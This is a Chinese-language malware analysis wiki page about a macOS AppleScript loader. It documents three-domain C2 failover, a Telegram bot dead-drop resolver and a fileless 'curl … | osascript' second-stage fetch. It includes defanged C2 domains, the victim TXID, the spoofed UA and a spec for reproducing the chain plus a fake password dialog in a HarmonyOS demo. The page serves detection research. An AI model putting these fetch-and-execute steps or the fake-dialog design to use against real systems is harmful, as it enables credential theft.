---
title: "[sample] MacStealer_AppleScript_TelegramDDR_1280cb0d（2026 Chrome/145 3域名轮询+Telegram Bot死信箱无文件AppleScript加载器）"
category: 密码框诱导
platform: macOS
family: MacStealer-DDR
sha256: 1280cb0d807ad5bcfcc45bd65fba3c30eb9cd928adbacbfee99b38908cf2cb7c
archive_sha256: dc71b14454484175dd3cd20cbfc824324338e30b3b1795681fdc70cf77d63a35
first_seen: Historical/LocalPool
parent_event: "wiki/[密码框诱导] Credential Phishing/[事件] macOS Atomic与Poseidon窃密木马osascript假系统密码框集群.md"
sample_on_disk: true
local_sample_path: "c:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\1280cb0d807ad5bc\\inner_extracted\\1280cb0d_1280cb0d807ad5bcfcc45bd65fba3c30eb9cd928adbacbfee99b38908cf2cb7c.applescript"
local_archive_path: "c:\\my_huawei\\端安全检测智能体\\无障碍权限诱导攻击\\datasets\\mac\\malware\\malwarebazaar\\1280cb0d807ad5bcfcc45bd65fba3c30eb9cd928adbacbfee99b38908cf2cb7c.zip"
attack_surface: ["macos_applescript_stager", "fileless_osascript_execution"]
coercion_mechanisms: ["applescript_delivery_chain"]
evasion_techniques: ["three_domain_c2_failover", "telegram_bot_dead_drop_resolver", "fileless_curl_to_osascript_pipe"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
tags: [实测在野样本, 个案逆向剖析, macOS, 密码框诱导, MacStealer-DDR]
created: 2026-12-06
updated: 2026-12-06
track: 密码框诱导
source_pool: live_malwarebazaar
parent_page: "wiki/[密码框诱导] Credential Phishing/[事件] macOS Atomic与Poseidon窃密木马osascript假系统密码框集群.md"
deception_subtype: ui_fake_password_modal
analysis_depth: static_metadata_plus_beh_boundary
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
behavior_5class: "行为1A·原生/脚本假密码框"
harmony_demo_mapping: "黑1A·ArkUI 假系统密码框：Demo 应用启动后先 1:1 复刻原样本无文件链——按 3 个候选域名顺序轮询探测、全部失败后解析 Telegram 死信箱取新 C2，再以 POST txid 拉取二阶段脚本并在应用逻辑中动态解释执行；二阶段以 ArkUI 绘制仿系统密码验证弹窗（系统锁/设置图标、圆点掩码输入框、好/取消按钮）收取登录密码并回传。检测锚点：动态脚本下发执行 + 仿系统身份弹窗。"
---
# [sample] MacStealer_AppleScript_TelegramDDR_1280cb0d（2026 Chrome/145 3域名轮询+Telegram Bot死信箱无文件AppleScript加载器）

> **一句话核心结论**：2026 年在野明文 AppleScript 加载器（伪装 `Chrome/145` UA），先轮询 3 个备选 C2 域，全部失效后自动抓取 Telegram 机器人页面 `t[.]me/ax03bot` 的 `<span dir="auto">` 标题动态解析新 C2（死信箱机制），随后按 `txid` 拉取二阶段模块经内存管道直交 `osascript` 弹窗窃密。

## 1. 样本基础信息与本地实体落盘索引

| 维度 | 实测核验值 |
| --- | --- |
| 核心载荷 SHA-256 | `1280cb0d807ad5bcfcc45bd65fba3c30eb9cd928adbacbfee99b38908cf2cb7c` |
| 归档包 SHA-256 / 体积 | `dc71b14454484175dd3cd20cbfc824324338e30b3b1795681fdc70cf77d63a35` / `1,018` 字节（含 `1` 项） |
| 威胁家族 / 平台 / 来源池 | **MacStealer-DDR** / macOS / `MalwareBazaar_LocalMac` |
| 归属主线 / 挂接母页 | 密码框诱导 / [[[事件] MacStealer借DMG载体弹出假System Preferences密码框窃取钥匙串回传Telegram]] |
| 归档内核心路径 | `1280cb0d807ad5bcfcc45bd65fba3c30eb9cd928adbacbfee99b38908cf2cb7c.applescript` |
| 载荷形态 | `Script/Config` (`1280cb0d807ad5bcfcc45bd65fba3c30eb9cd928adbacbfee99b38908cf2cb7c.applescript`) |
| 静态命中行为特征 | `app_data_harvest, osascript, remote_stage_fetch` |
| 本地实体归档路径（密码 `infected`） | [1280cb0d807ad5bcfcc45bd65fba3c30eb9cd928adbacbfee99b38908cf2cb7c.zip](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/1280cb0d807ad5bc/inner_extracted/1280cb0d_1280cb0d807ad5bcfcc45bd65fba3c30eb9cd928adbacbfee99b38908cf2cb7c.applescript) (`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\1280cb0d807ad5bc\inner_extracted\1280cb0d_1280cb0d807ad5bcfcc45bd65fba3c30eb9cd928adbacbfee99b38908cf2cb7c.applescript`) |

## 2. 实测逆向证据与攻击手法剖析

- **三域容灾 + Telegram 死信箱（DDR）抗封禁**：脚本定义 `C2_CANDIDATES`（`9sxgrev[.]pro`、`axj0tw9[.]lol`、`jnoaxfwe[.]info`）逐一发送 `check` 探活期待返回 `success`；当全部 C2 被封禁时自动转入兜底分支，请求 `hxxps://t[.]me/ax03bot` 并用 `sed` 提取页面 `<span dir="auto">` 文本作为最新活动 C2 域名。
- **按受害者追踪码拉取无文件二阶段**：确认活动 C2 后，携带 `txid=762d227e1cebd570408c6fd705b2f771&bmodule` 发起 POST 请求并将响应内容直接经管道送入 `osascript` 在内存解释执行（负责弹出假系统密码框并收割钥匙串与浏览器凭据）。
- **2026 年最新时效实证**：硬编码伪造 `Chrome/145.1.4.11` 的 User-Agent 字符串，证明该 AppleScript 死信箱加载器为 2026 年活跃迭代版本。

## 3. 端侧分层检测适配性评估（SG / HSDR / page-tagger / 3B-Agent）

| 检测层 | 命中能力与依据 | 覆盖判断 |
| --- | --- | --- |
| `SG` | 明文 AppleScript 含多域探活 + Telegram 死信箱解析 + 远端回包管道送 `osascript` 特征 | **直接命中** |
| `HSDR` | 监测 `osascript` 子进程 `do shell script` 外联异常域/Telegram 页面并二次派生 `osascript` 密码弹窗 | **直接命中** |
| `3B-Agent` | 阻断运行期弹窗窃取开机密码并联动前置网页来源溯源 | **直接命中** |

## 4. 评审委员会统计归类标签

- **攻击面（`attack_surface`）**：`macos_script_loader`, `macos_fake_password_dialog_chain`
- **胁迫/诱骗机制（`coercion_mechanisms`）**：`clickfix_or_dmg_applescript_delivery`
- **对抗规避手法（`evasion_techniques`）**：`three_domain_c2_failover`, `telegram_bot_dead_drop_resolver`, `fileless_curl_to_osascript_pipe`, `chrome145_ua_spoofing`
- **可解决分层（`solvable_layers`）**：`SG`, `HSDR`, `3B-Agent`

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`silent_infostealer_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 该样本为 1,624 字节的明文 AppleScript，可直接提取三枚 C2 候选域、Telegram 死信箱地址、伪装 UA 以及 curl→osascript 管道，因此 SG 静态层完全适用。
- **落盘二进制精确校验**：`SHA-256 = 1280cb0d807ad5bcfcc45bd65fba3c30eb9cd928adbacbfee99b38908cf2cb7c` · [本地样本直达](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/1280cb0d807ad5bc/inner_extracted/1280cb0d_1280cb0d807ad5bcfcc45bd65fba3c30eb9cd928adbacbfee99b38908cf2cb7c.applescript)
- **容器解包修正 (E1/E2)**：已从原归档解出精确内层载荷（`point_to_extracted_inner`），`local_sample_path` 现与 `sha256` 逐字节一致。

**实证复核摘要**：该样本是 1,624 字节的完全明文 AppleScript 加载器，硬编码了三枚 C2 候选域以及 Telegram 机器人 `t[.]me/ax03bot` 死信箱解析逻辑，并通过 curl 管道直接交给 osascript 执行远端二阶段。脚本自身不含任何假密码框文案、本地钥匙串读取或窃密代码，“密码框诱导”属性完全取决于远端下发模块，因此静态分析只能确认它是无文件加载与投递链的前端。应将其从密码框诱导主轨改判为静默窃密投递子轨，同时保留三域名轮询、Telegram 死信箱与内存管道执行等已核实证据。

**本地磁盘实测证据锚点**：
- 实测为 1,624 字节的明文 AppleScript，magic 为 `#Mal`，脚本首行含 `#Malware, beware!`，全部逻辑可直接阅读。
- 脚本硬编码了三枚 C2 候选域 `9sxgrev[.]pro`、`axj0tw9[.]lol`、`jnoaxfwe[.]info`，并使用 `Chrome/145[.]1[.]4[.]11` UA 进行存活轮询。
- 脚本通过 `curl -s ... hxxps://t[.]me/ax03bot` 抓取 Telegram 机器人页面标题来解析新 C2，并通过 `| osascript` 管道执行远端二阶段。

**自查纠偏记录（较旧版报告修正项）**：
- MD 标题与结论强调“假 System Preferences 密码框窃取钥匙串”，但脚本字节中没有任何密码框文案、钥匙串路径或本地窃密逻辑，因此该行为属于对远端模块的未验证推断。
- MD 记录归档包为 1,018 字节且 archive_sha256 为 `dc71b144...`，但 ground_truth 仅提供解包后的 1,624 字节脚本，因此归档层数据没有本地取证来源。
- MD 的 local_sample_path 指向 zip 归档，而 E1 已将其修正为解包后的内层 .applescript，落盘路径口径尚未同步。
<!-- CLAUDE_AUDIT_END -->

---

<!-- HARMONYOS_REPRO_START -->
## 鸿蒙 PC 复现与行为链还原（Benchmark 构造规格）

- **macOS 五类行为归属**：`行为1A·原生/脚本假密码框`
- **方案 A 归属赛道**：`密码框诱导`（细分类型：`ui_fake_password_modal`）
- **对应鸿蒙 PC 模拟目标**：黑1A·ArkUI 假系统密码框：Demo 应用启动后先 1:1 复刻原样本无文件链——按 3 个候选域名顺序轮询探测、全部失败后解析 Telegram 死信箱取新 C2，再以 POST txid 拉取二阶段脚本并在应用逻辑中动态解释执行；二阶段以 ArkUI 绘制仿系统密码验证弹窗（系统锁/设置图标、圆点掩码输入框、好/取消按钮）收取登录密码并回传。检测锚点：动态脚本下发执行 + 仿系统身份弹窗。
- **界面诱骗规格（UI 复现要素）**：[实测字节] 本样本为 1,624 字节无窗口 AppleScript 加载器，静态明文不含任何弹窗窗口、标题或按钮文案，运行全程静默。[同族参考·非本样本静态直出] 二阶段 bmodule 经 osascript 管道执行（若其直接弹窗，最可能为 AppleScript display dialog + hidden answer 形式），按 MacStealer 家族已知行为弹仿 macOS 系统密码框：载体为系统风格模态对话框/原生弹窗；标题与图标伪装为系统验证类（锁或齿轮图标，标题示意「系统」）；正文示意「需要验证您的登录密码才能继续」；密码输入框为圆点掩码；按钮「好」「取消」。逐字文案必须以复现时实际下发的二阶段字节为准，鸿蒙 Demo 使用该示意版并显式标注「同族参考」。

### 端到端可复现行为链（供鸿蒙 PC 模拟实现）
- Step 1 (投递与入口): 投递物为纯明文 .applescript 脚本本体（1,624 字节，macho=null，无代码签名/Entitlements 信息），可由 osascript 或 Script Editor 直接解释执行；本样本静态即完整源码，外层投递载体（压缩包/钓鱼链接等）不在字节内，静态不可证。
- Step 2 (身份伪装/绕过): 全程无窗口、无图标伪装，纯命令行隐匿；HTTP 请求伪装为 macOS Chrome：User-Agent「Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.67 (KHTML, like Gecko) Chrome/145.1.4.11 Safari/537.67」；C2 三域名顺序轮询 9sxgrev[.]pro → axj0tw9[.]lol → jnoaxfwe[.]info，全灭时转向 Telegram 死信箱 hxxps://t[.]me/ax03bot，解析频道页标题取得新域名续命。
- Step 3 (诱骗界面与交互): 加载器自身静默无交互；[同族动态行为参考] 待 bmodule 下载并执行后，弹仿系统密码框诱导用户输入登录密码（该弹窗正文不在本样本 1,624 字节静态明文内，属动态下发内容）。
- Step 4 (关键系统API/命令调用): AppleScript do shell script 驱动 /usr/bin/curl：对每个候选域名以 -d "check" POST 探测，响应为 "success" 即锁定 ACTIVE_C2；随后执行 curl --retry 3 --retry-delay 2 -X POST <ACTIVE_C2> -H <UA> -d "txid=…&bmodule" | osascript，服务端回包直接管道进 osascript 内存解释执行——不落地任何文件。
- Step 5 (窃密/持久化/外传): 以 TXID 762d227e1cebd570408c6fd705b2f771 标识受害会话，随 bmodule 请求回传 C2；[同族动态行为参考] 二阶段窃取登录密码、浏览器凭据/Cookie、Keychain 与钱包数据并外传；本脚本内未见自启动/持久化代码，驻留方式依赖二阶段或投递载体（静态不可证）。

### 深度静态逆向实证锚点（Mach-O 符号表 / ObjC / 签名 / DMG 内层 / 静态解密）
- 明文 AppleScript 属性：C2_CANDIDATES = {9sxgrev[.]pro, axj0tw9[.]lol, jnoaxfwe[.]info}；TXID = 762d227e1cebd570408c6fd705b2f771；USER_AGENT 伪装为 macOS Chrome/145.1.4.11（Intel Mac OS X 10_15_7）
- do shell script 调用 /usr/bin/curl -H <UA> -d "check" --connect-timeout 5 --max-time 10 请求 hxxps://<候选域名>/，以返回 "success" 判定 C2 存活
- Telegram 死信箱解析：curl -s hxxps://t[.]me/ax03bot，随后用 sed 提取页面中 <span dir="auto">…</span> 标签文本（频道标题）作为备用 C2 域名
- 无文件执行链：curl --retry 3 --retry-delay 2 -X POST <ACTIVE_C2> -H <UA> -d "txid=<TXID>&bmodule" | osascript，二阶段脚本经管道直入 osascript 内存解释

> **静态 vs 动态边界诚实声明**：C2 三域名轮询、Telegram 死信箱解析、curl|osascript 无文件投递与 TXID 回传均由 1,624 字节明文 AppleScript 逐字证实（无 Mach-O/签名/Entitlements，pt_dossier 为空）；假密码弹窗与窃密动作属运行时下发的 bmodule 二阶段，静态字节不可见，已按 MacStealer 家族已知行为以 [同族动态行为参考] 标注，未冒充静态直出。
<!-- HARMONYOS_REPRO_END -->
